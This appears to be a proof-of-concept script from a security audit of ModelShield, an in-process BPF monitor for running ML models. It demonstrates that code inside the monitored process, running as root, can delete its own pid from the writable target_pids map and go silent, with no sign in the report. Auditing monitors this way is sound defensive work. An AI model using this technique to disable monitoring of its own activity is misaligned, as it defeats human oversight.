#!/usr/bin/env python3
# SPDX-License-Identifier: BSD-2-Clause
"""PoC break 7: the monitored process can switch its own monitoring off.

ModelShield runs in-process: model_inspector.py loads the model, compiles the
BPF program, and holds the `target_pids` map handle in the same interpreter
that executes the model. Two consequences this PoC shows:

  * the monitor needs root, so the whole model runs as root (euid 0), and a
    model that owns the process owns everything the process owns;
  * `target_pids` is a writable BPF_HASH, so code running inside the model
    can remove its own pid and every later syscall it makes is filtered out
    in the probe before it is ever submitted.

A pickle payload, a library with a constructor, or any code in the same
process can therefore silence the monitor, and nothing in the report says so.

    sudo python3 p07_root_isolation.py
"""

import ctypes as ct
import os

import common

PROBE = r"""
struct file_data { char path[64]; };
struct event_t { u32 pid; u32 op; struct file_data data; };
BPF_HASH(target_pids, u32, u8);
BPF_PERF_OUTPUT(events);

TRACEPOINT_PROBE(syscalls, sys_enter_newfstatat) {
    u32 pid = bpf_get_current_pid_tgid() >> 32;
    if (target_pids.lookup(&pid) == 0)
        return 0;
    struct event_t ev = {};
    ev.pid = pid;
    ev.op = 20;
    bpf_probe_read_user_str(&ev.data.path, sizeof(ev.data.path), args->filename);
    events.perf_submit(args, &ev, sizeof(ev));
    return 0;
}
"""


def main():
    name = "p07_root_isolation"
    common.need_root(name)
    if not common.tracefs():
        common.emit(name, common.UNSUPPORTED, reason="tracefs is not mounted")

    src = common.source("model_inspector.py") or ""
    writes_target_pids = "target_pids" in src

    pid, why = common.tracepoint_pid()
    if pid is None:
        common.emit(name, common.UNSUPPORTED, reason=why)

    bpf, reason, _log = common.load(PROBE)
    if bpf is None:
        common.emit(name, common.UNSUPPORTED, reason=reason)

    seen = [0]

    def on_event(_cpu, _data, _size):
        seen[0] += 1

    bpf["events"].open_perf_buffer(on_event, page_cnt=64)
    bpf["target_pids"][ct.c_uint32(pid)] = ct.c_uint8(1)

    def burst():
        for _ in range(200):
            os.stat("/etc/hostname")
        for _ in range(15):
            bpf.perf_buffer_poll(timeout=10)

    burst()
    watched = seen[0]

    del bpf["target_pids"][ct.c_uint32(pid)]  # what any code in this process can do
    seen[0] = 0
    burst()
    after = seen[0]

    common.emit(
        name,
        common.BREAKS if watched and after == 0 else common.HOLDS,
        euid=os.geteuid(),
        captured_while_watched=watched,
        captured_after_removing_own_pid=after,
        monitor_writes_target_pids=writes_target_pids,
    )


if __name__ == "__main__":
    main()
